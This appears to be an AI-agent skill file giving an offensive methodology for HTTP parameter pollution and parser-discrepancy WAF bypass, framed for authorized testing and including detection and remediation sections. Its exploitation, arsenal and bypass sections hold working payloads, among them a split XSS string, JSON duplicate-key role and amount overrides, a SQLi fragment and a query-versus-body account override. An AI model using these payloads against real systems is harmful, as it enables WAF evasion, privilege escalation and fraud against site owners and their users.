---
name: godmode-parameter-pollution
description: "HTTP Parameter Pollution (HPP) and parameter/parser-discrepancy abuse for authorized web testing: exploit server-specific handling of duplicate query/body parameters (first-wins, last-wins, comma-join, array), ASP.NET comma-concatenation to split payloads past a WAF, JSON duplicate-key and array/type-confusion pollution, multipart boundary discrepancies (WAFFLED), and parameter cloaking for cache/auth/logic bypass. Covers per-framework parsing tables, WAF evasion by splitting a signature across polluted params, and tooling (Param Miner, bypass-level counts). Load when a request has duplicable parameters, when a WAF blocks a clean payload, when front-end and back-end may parse params differently, or when testing auth/logic that trusts a single parameter value. Companion arsenal.md (per-stack pollution set) and bypasses.md (parser-differential tree)."
version: "1.1.0"
last_verified: "2026-12-25"
category: web
surface: "Web application / API parameter parsing"
severity: high
difficulty: intermediate
triggers:
  - "parameter pollution"
  - "hpp"
  - "http parameter pollution"
  - "duplicate parameters"
  - "json duplicate keys"
  - "parameter cloaking"
  - "waf bypass parameter"
  - "parser discrepancy"
tags:
  - parameter-pollution
  - hpp
  - waf-bypass
  - parser-differential
  - web
mitre:
  - T1190
cwe:
  - CWE-235
  - CWE-436
  - CWE-20
owasp:
  - "A03:2021"
  - "WSTG-INPV-04"
capec:
  - CAPEC-460
tools:
  - burp-suite
  - param-miner
  - ffuf
  - curl
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-waf-bypass
  - godmode-web-cache-poisoning
  - godmode-sqli
  - godmode-xss
authorization: required
sources:
  - title: "OWASP WSTG — Testing for HTTP Parameter Pollution (WSTG-INPV-04)"
    url: "https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Injection_Testing/04-Testing_for_HTTP_Parameter_Pollution"
    kind: standard
  - title: "Ethiack — Bypassing WAFs for fun and JS injection with parameter pollution"
    url: "https://blog.ethiack.com/blog/bypassing-wafs-for-fun-and-js-injection-with-parameter-pollution"
    date: "2025-09"
    kind: research
  - title: "WAFFLED: Exploiting Parsing Discrepancies to Bypass Web Application Firewalls (arXiv:2503.10846)"
    url: "https://arxiv.org/abs/2503.10846"
    date: "2025-03"
    kind: research
  - title: "Acunetix — What is HTTP parameter pollution (HPP)?"
    url: "https://www.acunetix.com/blog/whitepaper-http-parameter-pollution/"
    kind: blog
  - title: "Imperva — HTTP Parameter Pollution"
    url: "https://www.imperva.com/learn/application-security/http-parameter-pollution/"
    kind: docs
  - title: "PayloadsAllTheThings — HTTP Parameter Pollution"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings"
    kind: research
---

# HTTP Parameter Pollution & Parser Discrepancy — Offensive Testing Methodology

HPP sends the *same* parameter more than once (or in a conflicting location) and exploits the fact that frameworks disagree on which value to use. The front-end WAF might read the first value, the back-end the last — or ASP.NET might helpfully *concatenate* them with commas, letting you reassemble a payload the WAF never saw whole. Modern HPP is really about **parser discrepancies**: query vs body, duplicate JSON keys, array/type confusion, and multipart boundary parsing — any seam where two components read the same input differently.

> **Authorization:** Parameter pollution is used to bypass access control and WAFs and to feed other injections — exploit only within a written scope, and keep the delivered payload benign (a proof marker, not a destructive action). See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Map parameters** (query, body, JSON, multipart, headers) and find ones that influence auth, logic, or are reflected.
2. **Fingerprint the stack** (server header, framework tells) to predict duplicate-handling behaviour.
3. **Pollute**: send the parameter twice with different values and observe which one the app uses.
4. **Hunt for a discrepancy**: does the WAF/front-end pick a different value than the back-end? Does query override body (or vice versa)?
5. **Weaponize**: split a blocked signature across duplicates (WAF bypass), cloak a parameter to poison cache/logic, or override a trusted value.
6. **Prove impact** with the minimal benign PoC and recommend canonicalization.

---

## Reconnaissance & Surface Mapping

```bash
# Fingerprint the server/framework — duplicate handling is per-stack.
curl -sI https://target.example/ | grep -iE 'server|x-powered-by|x-aspnet-version'
# Baseline a parameter's behaviour, then pollute it.
curl -s 'https://target.example/search?q=hello'
curl -s 'https://target.example/search?q=hello&q=world'   # which value wins?
```

### Per-framework duplicate-parameter handling (predict before you test)

| Technology / parser | `?p=a&p=b` resolves to | Notes |
|---|---|---|
| ASP.NET / IIS (`HttpUtility.ParseQueryString`) | `a,b` (comma-joined) | **Enables payload-splitting** across duplicates |
| PHP / Apache | `b` (last wins) | earlier values discarded |
| JSP / Tomcat, Spring `getParameter()` | `a` (first wins) | `getParameterValues()` sees both |
| Python (Flask `request.args.get`) | `a` (first) | `getlist()` sees both |
| Python (Django `GET[...]`) | `b` (last) | `getlist()` sees both |
| Node.js / Express (`qs`) | `['a','b']` (array) | array/type confusion |
| Go `net/http` `r.FormValue` | `a` (first) | `r.Form[...]` sees both |
| Ruby on Rails / Rack | `b` (last) | `p[]`/`p;` cloaking tricks |

Values drift across versions — **verify empirically**, use the table only to prioritize.

---

## Detection & Triage

```
# Decision tree
?p=a&p=b -> app shows "a" ............. first-wins (JSP/Flask/Go/first-param)
?p=a&p=b -> app shows "b" ............. last-wins  (PHP/Django/Rails)
?p=a&p=b -> app shows "a,b" .......... comma-join (ASP.NET) -> payload splitting available
?p=a&p=b -> app shows ["a","b"] ...... array (Express/qs) -> array/type confusion
WAF blocks ?p=<payload> but allows split across ?p=..&p=..  -> WAF/back-end differential
query value overrides body (or vice versa)  -> location discrepancy (auth/logic bypass)
```

The money question: **does the WAF evaluate a different value than the application?** Put a clearly-malicious token in one copy and the real payload in another and see which gets blocked vs which executes.

---

## Exploitation

### ASP.NET comma-concatenation — split a payload past the WAF (Ethiack, 2025)

`HttpUtility.ParseQueryString()` joins duplicate query params with commas, and JavaScript treats comma-separated expressions as valid code. A WAF inspecting each parameter in isolation never sees the whole signature:

```text
# Each fragment alone looks benign; ASP.NET rebuilds -> 1',alert(document.domain),'2
?q=1'&q=alert(document.domain)&q='2
# Reflected into a JS string/attribute context, the commas chain the expressions.
```

Ethiack reports overall WAF bypass rising from ~17.6% (plain injection) to ~70.6% with advanced parameter-pollution splitting against ASP.NET behind strict WAFs. Only applicable where the stack comma-joins (ASP.NET/classic ASP), not array-based stacks (Go/Zope).

### JSON pollution — duplicate keys & type confusion

Most JSON parsers accept duplicate keys but pick *different* ones (first vs last); a WAF and the app may disagree:

```json
{"role":"user","role":"admin"}
{"amount":1,"amount":1000000}
```

Type/array confusion where the app expects a scalar:

```json
{"username":"admin","username":["admin","x"]}
{"filter":"active"}  vs  {"filter":["active","' OR 1=1-- -"]}
```

### Multipart / content-type discrepancies (WAFFLED, 2025)

Front-end WAF and back-end disagree on multipart boundary parsing, parameter ordering, or `Content-Type` interpretation. Smuggle the real value in a part the WAF skips (duplicate `Content-Disposition` name, boundary edge cases, or `charset`/nested boundary tricks). The WAFFLED study confirmed 1,207 such bypasses across AWS, Azure, Cloud Armor, Cloudflare, and ModSecurity.

### Query-vs-body and location override

If the same name exists in both query string and body, servers differ on precedence. Use it to override a value the app trusts from one location but the WAF inspects in the other:

```http
POST /transfer?account=victim HTTP/1.1
Content-Type: application/x-www-form-urlencoded

account=attacker&amount=1
```

### Parameter cloaking (cache / Rails)

Hide a second parameter using a non-standard delimiter the cache/front-end ignores but the back-end parses (`;` in Rails/Rack, extra `&`). Pairs directly with `godmode-web-cache-poisoning` to slip an unkeyed/extra parameter into a cached response.

```text
GET /path?utm=1;malicious=payload   # cache keys on utm, back-end also parses malicious
```

### Feeding other injections

HPP is a delivery mechanism: split SQLi / XSS / command payloads across duplicates to evade signatures, then let the vulnerable sink reassemble them (`godmode-sqli`, `godmode-xss`).

---

## Payload Arsenal

Curated per-stack pollution set. The **full arsenal** — every framework's split/override syntax, the JSON duplicate-key/type-confusion catalogue, multipart-boundary smuggling variants (WAFFLED), cloaking delimiters per stack, and worked split-SQLi/split-XSS payloads — is in [`arsenal.md`](arsenal.md).

```text
# Resolve the stack's duplicate behavior first:
?p=a&p=b   ->  a        (first-wins: JSP/Tomcat, Spring getParameter, Flask .get, Go FormValue)
?p=a&p=b   ->  b        (last-wins:  PHP/Apache, Django GET[], Rails/Rack)
?p=a&p=b   ->  a,b      (comma-join: ASP.NET/IIS)  => payload SPLITTING available
?p=a&p=b   ->  [a,b]    (array:      Express/qs)    => array/type confusion

# ASP.NET comma-join JS-injection split (each fragment benign; ASP.NET rebuilds 1',alert(document.domain),'2):
?q=1'&q=alert(document.domain)&q='2

# JSON duplicate-key & type/array confusion (WAF and app may pick different keys):
{"role":"user","role":"admin"}            {"amount":1,"amount":1000000}
{"username":"admin","username":["admin","x"]}   {"filter":["active","' OR 1=1-- -"]}

# query-vs-body override (server trusts one location, WAF inspects the other):
POST /transfer?account=victim    body: account=attacker&amount=1

# parameter cloaking (delimiter the cache/front-end ignores, back-end parses):
/path?utm=1;malicious=payload            ?a=1&b=2%26c=3           ?p[]=admin
```

---

## Current Techniques & Recent CVEs

| Date | Technique / research | Applies to | Notes / Source |
|---|---|---|---|
| 2025-09 | **ASP.NET comma-join JS-injection split** — bypass strict WAFs by splitting a script across duplicate query params | ASP.NET / classic ASP behind WAFs | Ethiack; ~17.6% → ~70.6% bypass uplift; AWS WAF, F5 and Cyber Security Cloud reportedly failed in all scenarios |
| 2025-03 | **Parser-discrepancy bypasses** in JSON / multipart / XML (WAFFLED) | AWS, Azure, Cloud Armor, Cloudflare, ModSecurity | 1,207 confirmed bypasses via body-content-type/boundary manipulation; mitigation = RFC-strict normalization |
| ongoing | **JSON duplicate-key & array/type confusion** | APIs where WAF and app parse JSON differently | first-vs-last key selection divergence; scalar-vs-array coercion |
| ongoing | **Parameter cloaking** (`;`/extra delimiters) | Rails/Rack, caches | combine with cache poisoning (`godmode-web-cache-poisoning`) |
| ongoing | **Multipart boundary / `Content-Disposition` smuggling** — duplicate part names, odd boundaries, nested `charset`/boundary so the WAF skips the real part | multipart APIs behind signature WAFs | WAFFLED (arXiv:2503.10846) |

HPP itself is a technique, not a CVE; most catalogued CVEs are specific products inheriting a parser quirk — verify any CVE against its advisory. The 2025 research (Ethiack autonomous-hackbot run + WAFFLED academic study) confirms parser discrepancies now defeat major commercial WAFs at scale — fingerprint the specific WAF **and** back-end parser, because a split that beats one stack is inert on another.

---

## Bypass Playbook

This skill *is* a WAF-bypass primitive. The core idea: make the WAF and the application disagree about the request so the malicious value is only ever assembled *after* inspection. The **full tree** — every parser-differential class (query/body precedence, duplicate-param resolution, JSON key selection, multipart boundary, content-type confusion) mapped to the WAF+stack combo it defeats and the observable it leaves — is in [`bypasses.md`](bypasses.md).

```text
# Core differentials, from easiest to most exotic:
split across duplicates (ASP.NET comma-join)   ?q=1'&q=alert(document.domain)&q='2
first/last-wins WAF-vs-app mismatch            malicious in the copy the WAF ignores
query overrides body (or vice versa)           POST /x?p=clean  body: p=<payload>
JSON duplicate key (WAF reads first, app last) {"p":"clean","p":"<payload>"}
JSON scalar->array coercion                    {"p":["clean","<payload>"]}
multipart duplicate Content-Disposition name   two parts named "p"; WAF inspects one, app takes other
content-type confusion                         send JSON where WAF models form bodies, or vice versa
cloaking delimiter                             ?utm=1;p=<payload>  (Rails/Rack ';')
```

Combine with encoding/normalization and chunked tricks in `godmode-waf-bypass`, and with JSON-wrapping SQLi (`godmode-sqli`). Always fingerprint the specific WAF and back-end parser — pollution that bypasses one stack is inert on another.

---

## Proving Impact (Safe PoC)

- Deliver a **benign marker**: `alert(document.domain)` for reflected XSS via split, a read-only `version()` for a split SQLi, or showing a privileged value returned when you cloak `role`.
- Capture the exact request (both/all parameter copies), the WAF response to the *clean* payload (blocked), and the polluted request succeeding — that contrast is the finding.
- For auth/logic override, demonstrate the state the app used (e.g. it acted on `account=attacker`) without moving real value.
- Never ship a destructive payload "to be sure"; the split delivery is the point, not the damage.

## Detection / Defender View

- **In logs:** repeated identical parameter names in one request; query and body carrying the same name; JSON bodies with duplicate keys; requests with comma-joined values that reassemble to suspicious tokens; multipart requests with duplicate `Content-Disposition` names or odd boundaries.
- **Signatures/queries:** normalize before matching — count duplicate parameters/keys and alert on >1 for sensitive names (`role`, `amount`, `account`); flag divergence between WAF-parsed and app-parsed values if both are logged.
- **Hunt:** actions whose effective parameter value differs from what the edge logged; cache entries keyed on one value but serving another.

## Remediation

- **Canonicalize early and once:** reject duplicate parameters/keys outright, or define and enforce a single resolution rule (e.g. reject, don't silently join).
- **Reject duplicate JSON keys** at the parser (strict mode) and validate types (scalar where a scalar is expected).
- **Make the WAF and application parse identically** — same canonicalization, or a normalizing proxy in front that collapses duplicates before inspection.
- **Validate against a schema** (allowlist of parameter names/types/arity); treat unexpected arity as an error.
- **Don't trust a value from one location while validating another** — read security-relevant params from exactly one place.

## Engagement Cheatsheet

```bash
# 1. fingerprint stack
curl -sI https://target.example/ | grep -iE 'server|x-powered-by|x-aspnet'
# 2. resolve duplicate behaviour
curl -s 'https://target.example/search?q=a&q=b'     # a | b | a,b | [a,b]
# 3. if comma-join (ASP.NET): split payload  ?q=1'&q=alert(document.domain)&q='2
# 4. JSON: {"role":"user","role":"admin"} ; array: {"x":["ok","payload"]}
# 5. find WAF/back-end differential: malicious in one copy, real payload in another
# 6. prove with benign marker, show clean-payload blocked vs polluted succeeds -> "canonicalize/reject dupes"
```

## Pitfalls & OPSEC

- Duplicate-handling is **version-specific** — always verify empirically rather than trusting the table.
- Splitting only works when the sink **reassembles** the fragments into one executable/parsable value (JS commas, SQL concat, comma-joined filter) — confirm the reflection/sink context first.
- Some frameworks **reject** duplicate parameters entirely; that's a dead end, move on.
- Array/type confusion can crash the app (500s) — note it, but a crash isn't your goal; keep PoCs clean.
- Cloaking/pollution that works through a CDN may be stripped by an inner proxy — test the full chain.

## Key References

- CWE-235 (improper handling of extra params), CWE-436 (interpretation conflict), CWE-20 (improper input validation); OWASP A03:2021; WSTG-INPV-04; CAPEC-460; ATT&CK T1190.
- OWASP WSTG — Testing for HTTP Parameter Pollution — https://owasp.org/www-project-web-security-testing-guide/
- Ethiack — Bypassing WAFs with parameter pollution (2025) — https://blog.ethiack.com/blog/bypassing-wafs-for-fun-and-js-injection-with-parameter-pollution
- WAFFLED — parsing-discrepancy WAF bypasses (arXiv:2503.10846, 2025) — https://arxiv.org/abs/2503.10846
- Acunetix — HTTP Parameter Pollution — https://www.acunetix.com/blog/whitepaper-http-parameter-pollution/
- PayloadsAllTheThings — HPP — https://github.com/swisskyrepo/PayloadsAllTheThings
